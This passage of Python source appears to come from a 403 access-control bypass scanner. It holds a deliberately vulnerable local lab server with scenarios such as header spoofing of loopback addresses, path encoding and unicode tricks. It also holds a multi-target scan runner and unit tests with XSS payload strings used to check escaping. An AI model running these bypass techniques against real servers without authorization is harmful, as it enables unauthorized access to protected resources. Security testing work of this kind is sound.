            return 404, _NOTFOUND, [], False
        if scn == "homepage":
            if literal == target:
                return 403, _FORBIDDEN, [], False
            if norm == target:
                # routes to homepage (false positive: 200 but homepage body)
                return 200, _HOMEPAGE, [], False
            return 404, _NOTFOUND, [], False
        if scn == "loginredir":
            if literal == target:
                return 403, _FORBIDDEN, [], False
            if norm == target:
                return 302, b"", [("Location", "/login")], False
            return 404, _NOTFOUND, [], False
        if scn == "spa":
            if literal == target:
                return 403, _FORBIDDEN, [], False
            return 200, _SPA_SHELL, [], False   # SPA fallback for everything else
        if scn == "unstable":
            if literal == target:
                with _LabHandler._counter_lock:
                    n = _LabHandler._unstable_counter.get(target, 0)
                    _LabHandler._unstable_counter[target] = n + 1
                return (403 if n % 2 == 0 else 200), (_FORBIDDEN if n % 2 == 0 else _secret_body(scn)), [], False
            return 404, _NOTFOUND, [], False
        if scn == "parser404":
            if literal == target:
                return 403, _FORBIDDEN, [], False
            return 404, _NOTFOUND, [], False   # every mutation is a routing variation
        if scn == "waf403":
            edge = [("Server", "cloudflare"), ("CF-RAY", "7a1b2c3d4e5f-LAX")]
            if literal == target:
                return 403, _WAF_DENY, edge, False
            if sdec == target:                      # edge-decoded bypass behind the WAF
                return 200, _secret_body(scn), edge, False
            return 404, _NOTFOUND, edge, False
        if scn == "cdn403":
            edge = [("Via", "1.1 varnish"), ("X-Cache", "MISS from cache-lax"),
                    ("X-Served-By", "cache-lax-1234")]
            if literal == target:
                return 403, _FORBIDDEN, edge, False
            if norm == target:                      # slash normalization behind the CDN
                return 200, _secret_body(scn), edge, False
            return 404, _NOTFOUND, edge, False
        if scn == "duphost":
            if literal == target:
                hosts = self.headers.get_all("Host") or []
                if len(hosts) >= 2 and any(hv.strip() == "localhost" for hv in hosts):
                    return 200, _secret_body(scn), [], False
                return 403, _FORBIDDEN, [], False
            return 404, _NOTFOUND, [], False
        if scn == "fwdmismatch":
            if literal == target:
                if h.get("X-Forwarded-Proto", "") == "https":
                    return 200, _secret_body(scn), [], False
                return 403, _FORBIDDEN, [], False
            return 404, _NOTFOUND, [], False
        if scn == "combo":
            # neither the path representation NOR the trusted header works alone;
            # the bypass requires BOTH (tests the combination + causality engines).
            # Accept any normalized path representation (slash/dot/encoding) so the
            # combination is reachable regardless of which path axis the engine picked.
            if literal == target:
                return 403, _FORBIDDEN, [], False
            if norm == target or sdec == target:
                xff = any("127.0.0.1" in h.get(hd, "") for hd in IP_HEADERS)
                if xff:
                    return 200, _secret_body(scn), [], False
                return 404, _NOTFOUND, [], False    # path alone -> routing evidence, not 403
            return 404, _NOTFOUND, [], False
        if scn == "replayflap":
            if literal == target:
                return 403, _FORBIDDEN, [], False
            if norm == target:                      # 200 on first hit, flaps on replay
                with _LabHandler._counter_lock:
                    key = "flap:" + path
                    n = _LabHandler._unstable_counter.get(key, 0)
                    _LabHandler._unstable_counter[key] = n + 1
                if n % 2 == 0:
                    return 200, _secret_body(scn), [], False
                return 403, _FORBIDDEN, [], False
            return 404, _NOTFOUND, [], False
        if scn == "framework":
            edge = [("Server", "Apache-Coyote/1.1")]  # Tomcat-like stack
            if literal == target:
                return 403, _FORBIDDEN, edge, False
            if _collapse(path).rstrip(".") == target and _collapse(path) != target:
                return 200, _secret_body(scn), edge, False
            return 404, _NOTFOUND, edge, False
        if scn == "ipv4alt":
            # backend trusts only an ALTERNATIVE IPv4 representation of loopback
            if literal == target:
                vals = " ".join(h.get(hd, "") for hd in IP_HEADERS)
                if "2130706433" in vals or "0x7f" in vals.lower() or "127.1" in vals:
                    return 200, _secret_body(scn), [], False
                return 403, _FORBIDDEN, [], False
            return 404, _NOTFOUND, [], False
        if scn == "ipv6":
            if literal == target:
                vals = " ".join(h.get(hd, "") for hd in IP_HEADERS)
                if "::1" in vals or "::ffff:127.0.0.1" in vals:
                    return 200, _secret_body(scn), [], False
                return 403, _FORBIDDEN, [], False
            return 404, _NOTFOUND, [], False
        if scn == "unicode":
            if literal == target:
                return 403, _FORBIDDEN, [], False
            try:
                nfkc = unicodedata.normalize("NFKC", _sdecode(path))
            except Exception:
                nfkc = path
            if nfkc == target and path != target:
                return 200, _secret_body(scn), [], False
            return 404, _NOTFOUND, [], False
        if scn == "hopbyhop":
            # backend honours the LAST duplicate XFF value even when the edge should
            # have stripped/normalised it
            if literal == target:
                vals = self.headers.get_all("X-Forwarded-For") or []
                last = vals[-1].strip() if vals else ""
                if last == "127.0.0.1":
                    return 200, _secret_body(scn), [], False
                return 403, _FORBIDDEN, [], False
            return 404, _NOTFOUND, [], False
        if scn == "dynamiccdn":
            # genuine bypass, but the protected resource carries a fresh request-id on
            # every render: exact body hash flaps across replays, yet the normalized
            # hash is stable -> must still CONFIRM (tests normalized replay-stability).
            rid = rand_token(20)
            edge = [("Via", "1.1 varnish"), ("X-Request-Id", rid)]
            if literal == target:
                return 403, _FORBIDDEN, edge, False
            if norm == target:
                dyn = _secret_body(scn).replace(
                    b"</body>", b"<!-- request_id: " + rid.encode() + b" --></body>")
                return 200, dyn, edge, False
            return 404, _NOTFOUND, edge, False
        if scn == "redundant":
            # MANY path representations all bypass -> must cluster into ONE finding
            if literal == target:
                return 403, _FORBIDDEN, [], False
            if (norm == target or norm.lower() == target.lower() or sdec == target
                    or strip == target):
                return 200, _secret_body(scn), [], False
            return 404, _NOTFOUND, [], False
        return 404, _NOTFOUND, [], False

    def _handle(self) -> None:
        try:
            status, body, extra, _ = self._decide()
        except Exception as e:  # pragma: no cover - defensive
            status, body, extra = 500, ("lab-error: " + str(e)).encode(), []
        self._send(status, body, extra=extra)

    do_GET = _handle
    do_HEAD = _handle
    do_POST = _handle
    do_OPTIONS = _handle
    do_PUT = _handle
    do_DELETE = _handle
    do_PATCH = _handle
    do_TRACE = _handle


class LabServer:
    SCENARIOS = [
        ("case", STATE_CONFIRMED), ("enc", STATE_CONFIRMED), ("dblenc", STATE_CONFIRMED),
        ("slash", STATE_CONFIRMED), ("semi", STATE_CONFIRMED),
        ("ip", None), ("origin", None), ("referer", None), ("ua", None),
        ("method", STATE_METHOD_EVIDENCE), ("version", None),
        ("orig", None), ("rewrite", None),
        ("homepage", "FP"), ("loginredir", "FP"), ("spa", "FP"),
        ("unstable", "UNSTABLE"), ("parser404", "FP"),
        # extended scenarios (elite build)
        ("waf403", STATE_CONFIRMED), ("cdn403", STATE_CONFIRMED),
        ("duphost", None), ("fwdmismatch", None),
        ("combo", "COMBO"), ("replayflap", "TENTATIVE"), ("framework", STATE_CONFIRMED),
        # elite-v1.2 scenarios (new capability coverage)
        ("ipv4alt", None), ("ipv6", None), ("unicode", STATE_CONFIRMED),
        ("hopbyhop", None), ("dynamiccdn", STATE_CONFIRMED), ("redundant", "CLUSTER"),
    ]

    def __init__(self) -> None:
        self.server: Optional[ThreadingHTTPServer] = None
        self.thread: Optional[threading.Thread] = None
        self.port = 0

    def start(self) -> int:
        self.server = ThreadingHTTPServer(("127.0.0.1", 0), _LabHandler)
        self.port = self.server.server_address[1]
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()
        return self.port

    def stop(self) -> None:
        if self.server:
            self.server.shutdown()
            self.server.server_close()

    def url(self, scenario: str) -> str:
        return "http://127.0.0.1:%d/%s/secret" % (self.port, scenario)

# =============================================================================
# SECTION 25. Orchestration helpers (engine build + multi-target scan)
# =============================================================================
def build_engine(cfg: ScanConfig) -> Engine:
    budget = Budget(cfg.max_requests, cfg.per_target_budget)
    return Engine(timeout=cfg.timeout, retries=cfg.retries, verify_tls=cfg.verify_tls,
                  proxy=cfg.proxy, rate=cfg.rate, budget=budget,
                  extra_headers=cfg.extra_headers)


def scan_targets(raw_targets: List[str], cfg: ScanConfig,
                 engine: Optional[Engine] = None) -> List[TargetReport]:
    engine = engine or build_engine(cfg)
    scanner = Scanner(cfg, engine)
    targets: List[Target] = []
    reports: List[TargetReport] = []
    for raw in raw_targets:
        t = parse_target(raw, cfg.default_scheme)
        if t is None:
            rep = TargetReport(target_url=raw, eligible=False,
                               skip_reason="SKIPPED - could not parse target URL")
            reports.append(rep)
            continue
        targets.append(t)
    if cfg.concurrency <= 1 or len(targets) <= 1:
        for t in targets:
            reports.append(scanner.scan_target(t))
    else:
        with concurrent.futures.ThreadPoolExecutor(max_workers=cfg.concurrency) as ex:
            futs = {ex.submit(scanner.scan_target, t): t for t in targets}
            for fut in concurrent.futures.as_completed(futs):
                try:
                    reports.append(fut.result())
                except Exception as e:  # pragma: no cover - defensive
                    reports.append(TargetReport(target_url=futs[fut].url, eligible=False,
                                                skip_reason="ERROR: " + str(e)))
    return reports


# =============================================================================
# SECTION 26. Lab runner (end-to-end proof the brain works)
# =============================================================================
def _lab_config() -> ScanConfig:
    return ScanConfig(timeout=5.0, retries=0, allow_private=True, unsafe_methods=True,
                      replay=REPLAY_STANDARD, max_requests=60000, per_target_budget=900,
                      deep=True, default_scheme="http", progress=False, quiet=True)


def _evaluate_scenario(scn: str, expected: Any, report: TargetReport) -> Tuple[bool, str]:
    actionable = [f for f in report.findings if f.state in
                  (STATE_CONFIRMED, STATE_LIKELY, STATE_METHOD_EVIDENCE, STATE_TENTATIVE)]
    if expected == "UNSTABLE":
        ok = (not report.eligible) and "UNSTABLE" in report.skip_reason
        return ok, ("UNSTABLE baseline detected" if ok else
                    "expected UNSTABLE, got eligible=%s (%s)" % (report.eligible, report.skip_reason))
    if expected == "FP":
        ok = report.eligible and len(actionable) == 0
        return ok, ("correctly suppressed false positive" if ok else
                    "expected no finding, got %d: %s" %
                    (len(actionable), ", ".join(f.state for f in actionable)))
    # positive scenarios
    if not report.eligible:
        return False, "not eligible: " + report.skip_reason
    if not actionable:
        return False, "expected a finding, found none"
    states = {f.state for f in actionable}
    if expected == "COMBO":
        # must find a bypass whose minimal condition requires BOTH components
        combo_finds = [f for f in actionable
                       if "all of" in (f.minimal_condition or "")
                       or ("+" in f.family and f.required_condition)]
        if combo_finds:
            return True, "combination finding, minimal='%s'" % combo_finds[0].minimal_condition
        return False, "expected combination (all-of) minimal condition, got: " + \
            "; ".join("%s[min=%s]" % (f.state, f.minimal_condition) for f in actionable)
    if expected == "TENTATIVE":
        has_tent = STATE_TENTATIVE in states
        no_confirm = STATE_CONFIRMED not in states
        ok = has_tent and no_confirm
        return ok, ("replay-unstable -> TENTATIVE (not confirmed)" if ok else
                    "expected TENTATIVE and not CONFIRMED, got " + ",".join(states))
    if expected == "CLUSTER":
        # many bypassing representations must collapse into ONE path cluster with variants
        path_finds = [f for f in actionable if f.family == "path"]
        if len(path_finds) == 1 and path_finds[0].variants:
            return True, "clustered %d representations into 1 finding (+%d variants)" % (
                1 + len(path_finds[0].variants), len(path_finds[0].variants))
        return False, "expected 1 clustered path finding with variants, got %d path findings" % len(path_finds)
    if expected == STATE_CONFIRMED:
        ok = STATE_CONFIRMED in states
        return ok, ("CONFIRMED_BYPASS" if ok else "expected CONFIRMED, got " + ",".join(states))
    if expected == STATE_METHOD_EVIDENCE:
        ok = STATE_METHOD_EVIDENCE in states
        return ok, ("METHOD_BEHAVIOUR_EVIDENCE" if ok else "expected METHOD_EVIDENCE, got " + ",".join(states))
    # None -> any actionable bypass acceptable
    ok = bool(states & {STATE_CONFIRMED, STATE_LIKELY, STATE_METHOD_EVIDENCE})
    return ok, (",".join(states) if ok else "no actionable state: " + ",".join(states))


def run_lab(verbose: bool = False) -> int:
    print_banner()
    sprint(C.BOLD + ("LAB MODE - in-process vulnerable app (127.0.0.1), %d scenarios"
                     % len(LabServer.SCENARIOS)) + C.RESET)
    sprint("")
    lab = LabServer()
    port = lab.start()
    cfg = _lab_config()
    cfg.verbose = verbose
    passed = 0
    failed = 0
    try:
        for scn, expected in LabServer.SCENARIOS:
            # fresh engine per scenario: all scenarios share one authority (127.0.0.1:port)
            scanner = Scanner(cfg, build_engine(cfg))
            url = lab.url(scn)
            t = parse_target(url, "http")
            report = scanner.scan_target(t)
            ok, detail = _evaluate_scenario(scn, expected, report)
            tag = (C.GREEN + "PASS" + C.RESET) if ok else (C.RED + "FAIL" + C.RESET)
            exp = {None: "bypass", "FP": "no-finding", "UNSTABLE": "skip-unstable",
                   STATE_CONFIRMED: "CONFIRMED", STATE_METHOD_EVIDENCE: "METHOD_EVIDENCE"}.get(expected, str(expected))
            sprint("  [%s] %-11s expect=%-15s -> %s" % (tag, scn, exp, detail))
            if ok:
                passed += 1
            else:
                failed += 1
                if verbose:
                    for f in report.findings:
                        sprint(C.GREY + "        finding: %s %s %s" % (f.state, f.technique_id, f.mutation) + C.RESET)
    finally:
        lab.stop()
    sprint("")
    total = passed + failed
    color = C.GREEN if failed == 0 else C.RED
    sprint(color + C.BOLD + "LAB RESULT: %d/%d scenarios passed" % (passed, total) + C.RESET)
    return 0 if failed == 0 else 1


# =============================================================================
# SECTION 27. Self-test (offline unit + adversarial FP corpus)
# =============================================================================
class EncodingTests(unittest.TestCase):
    def test_pct_first(self):
        self.assertEqual(pct_encode_first("secret"), "%73ecret")

    def test_double_first(self):
        self.assertEqual(double_encode_first("secret"), "%2573ecret")

    def test_pct_all(self):
        self.assertEqual(pct_encode_all("/"), "%2F")

    def test_nth(self):
        self.assertEqual(pct_encode_nth("abc", 1), "a%62c")


class UrlTests(unittest.TestCase):
    def test_scheme_added(self):
        t = parse_target("example.com/admin")
        self.assertEqual(t.scheme, "https")
        self.assertEqual(t.path, "/admin")

    def test_query_preserved(self):
        t = parse_target("https://x.com/a?id=1&r=user")
        self.assertEqual(t.query, "id=1&r=user")
        self.assertEqual(t.path_query(), "/a?id=1&r=user")

    def test_fragment_dropped(self):
        t = parse_target("https://x.com/a#frag")
        self.assertTrue(t.had_fragment)
        self.assertNotIn("#", t.path_query())

    def test_default_port(self):
        t = parse_target("https://x.com/a")
        self.assertEqual(t.authority, "x.com")
        t2 = parse_target("https://x.com:8443/a")
        self.assertEqual(t2.authority, "x.com:8443")

    def test_bad_url(self):
        self.assertIsNone(parse_target("ftp://x.com/a"))
        self.assertIsNone(parse_target(""))


class PrivateHostTests(unittest.TestCase):
    def test_loopback(self):
        self.assertTrue(is_private_host("127.0.0.1"))
        self.assertTrue(is_private_host("localhost"))

    def test_private_v4(self):
        self.assertTrue(is_private_host("10.0.0.1"))
        self.assertTrue(is_private_host("192.168.1.1"))

    def test_public(self):
        self.assertFalse(is_private_host("93.184.216.34"))


class RedactionTests(unittest.TestCase):
    def test_header_redaction(self):
        self.assertEqual(redact_header("Authorization", "Bearer abc"), "<redacted>")
        self.assertEqual(redact_header("Accept", "*/*"), "*/*")

    def test_text_redaction(self):
        self.assertIn("<redacted>", redact_text("token=supersecretvalue&x=1"))
        self.assertIn("<redacted>", redact_text("Authorization: Bearer eyJabc"))


class FingerprintTests(unittest.TestCase):
    def _resp(self, status, body=b"hi", headers=None):
        return HttpResponse(status=status, reason="X", headers=headers or [("Content-Type", "text/html")],
                            body=body)

    def test_title(self):
        r = self._resp(200, b"<title>Hello World</title>")
        fp = Fingerprint.from_response(r)
        self.assertEqual(fp.title, "Hello World")

    def test_deny_markers(self):
        r = self._resp(403, b"Access Denied by policy")
        fp = Fingerprint.from_response(r)
        self.assertIn("access denied", fp.deny_markers)

    def test_json_like(self):
        r = self._resp(200, b'{"a":1}', headers=[("Content-Type", "application/json")])
        fp = Fingerprint.from_response(r)
        self.assertTrue(fp.json_like)


class TechTests(unittest.TestCase):
    def test_cloudflare_header(self):
        r = HttpResponse(status=403, headers=[("CF-RAY", "abc"), ("Server", "cloudflare")], body=b"")
        sigs = fingerprint_technology([r])
        self.assertTrue(has_tech(sigs, "cloudflare"))

    def test_iis(self):
        r = HttpResponse(status=403, headers=[("Server", "Microsoft-IIS/10.0")], body=b"")
        sigs = fingerprint_technology([r])
        self.assertTrue(has_tech(sigs, "iis"))


class ClassifierTests(unittest.TestCase):
    def _ctx(self):
        t = parse_target("https://x.com/admin")
        cfg = ScanConfig()
        ctx = ScanContext(target=t, cfg=cfg, engine=build_engine(cfg))
        ctx.calib.homepage_body = _HOMEPAGE
        ctx.calib.homepage_fp = Fingerprint.from_response(HttpResponse(status=200, body=_HOMEPAGE))
        ctx.calib.random_body = _NOTFOUND
        ctx.calib.random_fp = Fingerprint.from_response(HttpResponse(status=404, body=_NOTFOUND))
        ctx.calib.baseline_body = _FORBIDDEN
        return ctx

    def _mut(self):
        t = parse_target("https://x.com/admin")
        return Mutation("T-PATH", "path", "x", _req(t, "/admin/"), "path")

    def test_404_routing(self):
        ctx = self._ctx()
        st, reason, fp, checks, label = classify_transition(ctx, self._mut(), HttpResponse(status=404, body=b"nf"))
        self.assertEqual(st, STATE_ROUTING)

    def test_400_parser(self):
        ctx = self._ctx()
        st, _, _, _, _ = classify_transition(ctx, self._mut(), HttpResponse(status=400, body=b"bad"))
        self.assertEqual(st, STATE_PARSER)

    def test_login_redirect(self):
        ctx = self._ctx()
        r = HttpResponse(status=302, headers=[("Location", "/login")], body=b"")
        st, _, _, _, _ = classify_transition(ctx, self._mut(), r)
        self.assertEqual(st, STATE_AUTH_REDIRECT)

    def test_homepage_fp(self):
        ctx = self._ctx()
        r = HttpResponse(status=200, body=_HOMEPAGE, headers=[("Content-Type", "text/html")])
        st, _, _, _, _ = classify_transition(ctx, self._mut(), r)
        self.assertEqual(st, STATE_FP)

    def test_soft404_fp(self):
        ctx = self._ctx()
        r = HttpResponse(status=200, body=_NOTFOUND, headers=[("Content-Type", "text/html")])
        st, _, _, _, _ = classify_transition(ctx, self._mut(), r)
        self.assertEqual(st, STATE_FP)

    def test_distinct_candidate(self):
        ctx = self._ctx()
        r = HttpResponse(status=200, body=_secret_body("admin"), headers=[("Content-Type", "text/html")])
        st, _, _, _, _ = classify_transition(ctx, self._mut(), r)
        self.assertEqual(st, STATE_INTERESTING)

    def test_no_change_403(self):
        ctx = self._ctx()
        r = HttpResponse(status=403, body=_FORBIDDEN)
        st, _, _, _, _ = classify_transition(ctx, self._mut(), r)
        self.assertEqual(st, STATE_NO_CHANGE)


class SeverityConfidenceTests(unittest.TestCase):
    def test_confidence_confirmed(self):
        conf, state = confidence_for(stable=True, replays_done=3, distinct=True,
                                     single_variable=True, two_step_proven=False, method_evidence=False)
        self.assertEqual(conf, CONF_CONFIRMED)
        self.assertEqual(state, STATE_CONFIRMED)

    def test_confidence_likely(self):
        conf, state = confidence_for(stable=True, replays_done=2, distinct=True,
                                     single_variable=True, two_step_proven=False, method_evidence=False)
        self.assertEqual(state, STATE_LIKELY)

    def test_confidence_not_distinct(self):
        conf, state = confidence_for(stable=True, replays_done=3, distinct=False,
                                     single_variable=True, two_step_proven=False, method_evidence=False)
        self.assertEqual(conf, CONF_LOW)

    def test_severity_independent_of_name_only(self):
        t = parse_target("https://x.com/admin")
        cfg = ScanConfig()
        ctx = ScanContext(target=t, cfg=cfg, engine=build_engine(cfg))
        ctx.semantics = endpoint_semantics("/admin")
        # info state never gets high severity
        fp = Fingerprint(status=200, body_length=5000)
        self.assertEqual(severity_for(ctx, STATE_INTERESTING, fp), SEV_INFO)
        # confirmed admin with exposed content -> high
        self.assertEqual(severity_for(ctx, STATE_CONFIRMED, fp), SEV_HIGH)

    def test_method_evidence_capped(self):
        t = parse_target("https://x.com/x")
        cfg = ScanConfig()
        ctx = ScanContext(target=t, cfg=cfg, engine=build_engine(cfg))
        ctx.semantics = []
        fp = Fingerprint(status=200, body_length=5000)
        self.assertIn(severity_for(ctx, STATE_METHOD_EVIDENCE, fp), (SEV_LOW, SEV_MEDIUM))


class MutationTests(unittest.TestCase):
    def test_path_preserves_query(self):
        t = parse_target("https://x.com/admin?id=1")
        muts = gen_path(t)
        self.assertTrue(all("id=1" in m.request.raw_target for m in muts))

    def test_encoding_double(self):
        t = parse_target("https://x.com/admin")
        muts = gen_encoding(t)
        self.assertTrue(any("%2561" in m.request.raw_target or "%25" in m.request.raw_target for m in muts))

    def test_method_safe_default(self):
        t = parse_target("https://x.com/admin")
        muts = gen_method(t, unsafe=False)
        methods = {m.request.method for m in muts}
        self.assertIn("OPTIONS", methods)
        self.assertNotIn("DELETE", methods)

    def test_method_unsafe_optin(self):
        t = parse_target("https://x.com/admin")
        muts = gen_method(t, unsafe=True)
        methods = {m.request.method for m in muts}
        self.assertIn("DELETE", methods)

    def test_dedup(self):
        t = parse_target("https://x.com/admin")
        muts = gen_path(t) + gen_path(t)
        keys = {m.dedup_key() for m in muts}
        self.assertLess(len(keys), len(muts))


class OutputTests(unittest.TestCase):
    def _report(self):
        t = parse_target("https://x.com/admin")
        r = TargetReport(target_url=t.url, eligible=True,
                         baseline=Fingerprint(status=403, reason="Forbidden"))
        r.selection = Selection(selected=[(TECHNIQUE_BY_ID["T-PATH"], 0.8, "x")], skipped=[])
        r.hypotheses = [Hypothesis("H1", "stmt", ["path"], 0.7)]
        return r

    def test_json(self):
        s = to_json([self._report()])
        self.assertIn("403-Gone", s)
        json.loads(s)

    def test_csv(self):
        s = to_csv([self._report()])
        self.assertIn("finding_id", s)

    def test_markdown(self):
        s = to_markdown([self._report()])
        self.assertIn("# 403-Gone report", s)

    def test_html_basic(self):
        s = to_html([self._report()])
        self.assertIn("<!doctype html>", s.lower())
        ok, errs = validate_html(s)
        self.assertTrue(ok, "; ".join(errs))


class HtmlReportTests(unittest.TestCase):
    def _finding(self, **over) -> Evidence:
        t = parse_target("https://x.com/admin")
        base = dict(
            finding_id="403G-0001", target=t.url, timestamp="", technique_id="T-PATH",
            technique_name="Path normalization / representation", family="path",
            mutation="append trailing slash", request_method="GET", request_target=t.url + "/",
            request_headers=[], http_version="HTTP/1.1", canonical_status=403,
            response_status=200, response_headers=[], response_length=173, body_hash="h",
            content_type="text/html", title="", redirect_location="",
            replay_results=[{"status": 200, "hash": "a", "stable": True}],
            causality_results=[], minimal_condition="path", confidence=CONF_CONFIRMED,
            severity=SEV_HIGH, state=STATE_CONFIRMED, reason="200 TARGET_LIKE where 403 expected",
            root_cause="Path normalization / URL-matching discrepancy",
            why_it_matters="Protected resource reachable via alternate representation.",
            false_positive_checks=["passed homepage/SPA/soft-404 checks"],
            technology_signals=["Nginx (PROBABLE)"], hypothesis_before="H1=0.75",
            hypothesis_after="H1=1.00", research_sources=["RFC 3986 [authoritative/stable] - URI"],
            reproduction_curl="curl -sS -k -i --path-as-is 'https://x.com/admin/'",
            limitations="Validated access to the returned representation only.",
            semantic_label=SEM_TARGET_LIKE, response_timing_ms=12.3,
            safe_poc_raw="GET /admin/ HTTP/1.1\nHost: x.com\n\n",
            ablation_results=[{"component": "path", "classification": "SUFFICIENT"}])
        base.update(over)
        return Evidence(**base)

    def _report(self, findings):
        t = parse_target("https://x.com/admin")
        r = TargetReport(target_url=t.url, eligible=True,
                         baseline=Fingerprint(status=403, reason="Forbidden",
                                              content_type="text/html", body_length=124))
        r.signals = [TechSignal("Nginx", "server", SIG_PROBABLE, "server header")]
        r.selection = Selection(selected=[(TECHNIQUE_BY_ID["T-PATH"], 0.8, "primary axis")], skipped=[])
        r.hypotheses = [Hypothesis("H1", "edge blocks, backend normalizes", ["path"], 0.9)]
        r.findings = findings
        r.requests_sent = 80
        r.investigations = [{"technique": "T-PATH", "family": "path", "mutation": "trailing slash",
                             "transition": "403 -> 200", "state": STATE_CONFIRMED, "label": "TARGET_LIKE",
                             "reason": "ok"}]
        return r

    def test_wellformed_and_valid(self):
        doc = to_html([self._report([self._finding()])])
        ok, errs = validate_html(doc)
        self.assertTrue(ok, "validation errors: " + "; ".join(errs))

    def test_contains_finding(self):
        doc = to_html([self._report([self._finding()])])
        self.assertIn("403G-0001", doc)
        self.assertIn("CONFIRMED_BYPASS", doc)
        self.assertIn("SUFFICIENT", doc)          # ablation rendered
        self.assertIn("Full investigation log", doc)

    def test_injection_escaped(self):
        evil = "<script>alert(1)</script>"
        f = self._finding(mutation=evil, technique_name="<img src=x onerror=alert(1)>",
                          why_it_matters="\"><iframe src=javascript:alert(1)>")
        rep = self._report([f])
        rep.target_url = "https://x.com/<svg onload=alert(1)>"
        doc = to_html([rep])
        # raw active markup from content must NOT appear; escaped entities must
        self.assertNotIn("<script>alert(1)</script>", doc)
        self.assertNotIn("<img src=x onerror=", doc)
        self.assertNotIn("<iframe", doc.lower())
        self.assertIn("&lt;script&gt;", doc)
        ok, errs = validate_html(doc)
        self.assertTrue(ok, "escaped doc must still validate: " + "; ".join(errs))

    def test_no_findings_renders(self):
        doc = to_html([self._report([])])
        self.assertIn("No access-control bypass confirmed", doc)
        self.assertTrue(validate_html(doc)[0])

    def test_skipped_target_renders(self):
        t = parse_target("https://x.com/admin")
        r = TargetReport(target_url=t.url, eligible=False,
                         skip_reason="SKIPPED - canonical target is not consistently 403")
        doc = to_html([r])
        self.assertIn("SKIPPED", doc)
        self.assertTrue(validate_html(doc)[0])

    def test_validator_catches_malformed(self):
        ok, errs = validate_html("<!doctype html><html><head><title>x</title>"
                                 "<meta charset=utf-8></head><body><div><span></body></html>")
        self.assertFalse(ok)                      # unclosed <div>/<span>
        ok2, _ = validate_html("<html><body>no doctype</body></html>")
        self.assertFalse(ok2)

    def test_validator_flags_injected_script(self):
        ok, errs = validate_html("<!doctype html><html><head><meta charset=utf-8>"
                                 "<title>x</title></head><body><script>x</script></body></html>")
        self.assertFalse(ok)
        self.assertTrue(any("script" in e for e in errs))


class ResearchRegistryTests(unittest.TestCase):
    def test_every_family_has_sources(self):
        for t in TECHNIQUES:
            if t.research_key in RESEARCH_REGISTRY:
                self.assertTrue(len(RESEARCH_REGISTRY[t.research_key]) >= 1)

    def test_no_stub_status(self):
        for t in TECHNIQUES:
            self.assertIn(t.implementation_status, ("implemented", "research-detection"))

    def test_every_technique_has_research(self):
        # no technique may claim research backing without a research record
        for t in TECHNIQUES:
            self.assertTrue(t.research_sources(), "technique %s has no research sources" % t.technique_id)

    def test_research_freshness_reported(self):
        for sources in RESEARCH_REGISTRY.values():
            for s in sources:
                self.assertIn(s.freshness, ("stable", "current", "review-recommended"))


class LabLiveTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.lab = LabServer()
        cls.port = cls.lab.start()
        cls.cfg = _lab_config()

    @classmethod
    def tearDownClass(cls):
        cls.lab.stop()

    def _scan(self, scn):
        # fresh engine per scan: lab scenarios share one authority
        scanner = Scanner(self.cfg, build_engine(self.cfg))
        t = parse_target(self.lab.url(scn), "http")
        return scanner.scan_target(t)

    def test_case_confirmed(self):
        ok, detail = _evaluate_scenario("case", STATE_CONFIRMED, self._scan("case"))
        self.assertTrue(ok, detail)

    def test_enc_confirmed(self):
        ok, detail = _evaluate_scenario("enc", STATE_CONFIRMED, self._scan("enc"))
        self.assertTrue(ok, detail)

    def test_dblenc_confirmed(self):
        ok, detail = _evaluate_scenario("dblenc", STATE_CONFIRMED, self._scan("dblenc"))
        self.assertTrue(ok, detail)

    def test_ip_bypass(self):
        ok, detail = _evaluate_scenario("ip", None, self._scan("ip"))
        self.assertTrue(ok, detail)

    def test_rewrite_bypass(self):
        ok, detail = _evaluate_scenario("orig", None, self._scan("orig"))
        self.assertTrue(ok, detail)

    def test_homepage_fp(self):
        ok, detail = _evaluate_scenario("homepage", "FP", self._scan("homepage"))
        self.assertTrue(ok, detail)

    def test_unstable_skipped(self):
        ok, detail = _evaluate_scenario("unstable", "UNSTABLE", self._scan("unstable"))
        self.assertTrue(ok, detail)

    def test_parser404_no_finding(self):
        ok, detail = _evaluate_scenario("parser404", "FP", self._scan("parser404"))
        self.assertTrue(ok, detail)

    def test_waf403_confirmed(self):
        ok, detail = _evaluate_scenario("waf403", STATE_CONFIRMED, self._scan("waf403"))
        self.assertTrue(ok, detail)

    def test_combo_causality(self):
        rep = self._scan("combo")
        ok, detail = _evaluate_scenario("combo", "COMBO", rep)
        self.assertTrue(ok, detail)
        # the finding must carry ablation results naming necessary components
        combo = [f for f in rep.findings if "+" in f.family or "all of" in (f.minimal_condition or "")]
        self.assertTrue(combo, "no combination finding recorded")
        self.assertTrue(any(c.get("necessary") for c in combo[0].ablation_results),
                        "ablation did not identify a necessary component")

    def test_replayflap_tentative(self):
        ok, detail = _evaluate_scenario("replayflap", "TENTATIVE", self._scan("replayflap"))
        self.assertTrue(ok, detail)

    def test_duphost_bypass(self):
        ok, detail = _evaluate_scenario("duphost", None, self._scan("duphost"))
        self.assertTrue(ok, detail)

    def test_evidence_history_differs(self):
        # a confirmed path finding should have a non-empty, genuine hypothesis trail
        rep = self._scan("case")
        acts = [f for f in rep.findings if f.state == STATE_CONFIRMED]
        self.assertTrue(acts)
        self.assertTrue(acts[0].hypothesis_before)
        self.assertTrue(acts[0].semantic_label == SEM_TARGET_LIKE)
        self.assertTrue(acts[0].safe_poc_raw.startswith("GET "))


class SemanticTests(unittest.TestCase):
    def _calib(self):
        c = Calibration()
        c.homepage_body = _HOMEPAGE
        c.homepage_fp = Fingerprint.from_response(HttpResponse(status=200, body=_HOMEPAGE))
        c.random_body = _NOTFOUND
        c.random_fp = Fingerprint.from_response(HttpResponse(status=404, body=_NOTFOUND))
        c.baseline_body = _FORBIDDEN
        return c

    def _label(self, resp):
        c = self._calib()
        return c.classify_semantics(resp, Fingerprint.from_response(resp))[0]

    def test_homepage(self):
        self.assertEqual(self._label(HttpResponse(status=200, body=_HOMEPAGE)), SEM_HOMEPAGE)

    def test_soft404(self):
        self.assertEqual(self._label(HttpResponse(status=200, body=_NOTFOUND)), SEM_SOFT404)

    def test_target_like(self):
        self.assertEqual(self._label(HttpResponse(status=200, body=_secret_body("x"))), SEM_TARGET_LIKE)

    def test_challenge(self):
        self.assertEqual(self._label(HttpResponse(status=200, body=_WAF_DENY)), SEM_CHALLENGE)

    def test_login_redirect(self):
        self.assertEqual(self._label(HttpResponse(status=302, headers=[("Location", "/login")], body=b"")), SEM_LOGIN)

    def test_login_body(self):
